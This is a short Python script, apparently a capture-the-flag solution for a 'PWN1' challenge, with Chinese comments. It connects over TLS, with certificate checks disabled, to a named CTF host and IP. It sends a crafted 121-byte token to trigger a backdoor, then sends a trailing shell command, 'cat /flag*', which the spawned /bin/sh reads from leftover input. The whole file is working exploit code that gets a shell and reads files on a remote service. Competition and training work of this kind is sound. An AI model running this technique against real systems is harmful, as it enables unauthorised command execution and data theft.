#!/usr/bin/env python3
# PWN1 远程打靶 —— 宿主机直连（标准库），token 后门
import socket, ssl, time, sys

host = "hc2o6v5fydiaajdml6zbzncysy.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

token = b"dead-" + b"A" * 111 + b"-beef"
assert len(token) == 121

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

recvuntil(b"input your token: ")
# 一次性发 token + shell 命令（scanf %s 读 token 后 system("/bin/sh") 从残留 stdin 读命令）
s.sendall(token + b"\n" + b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
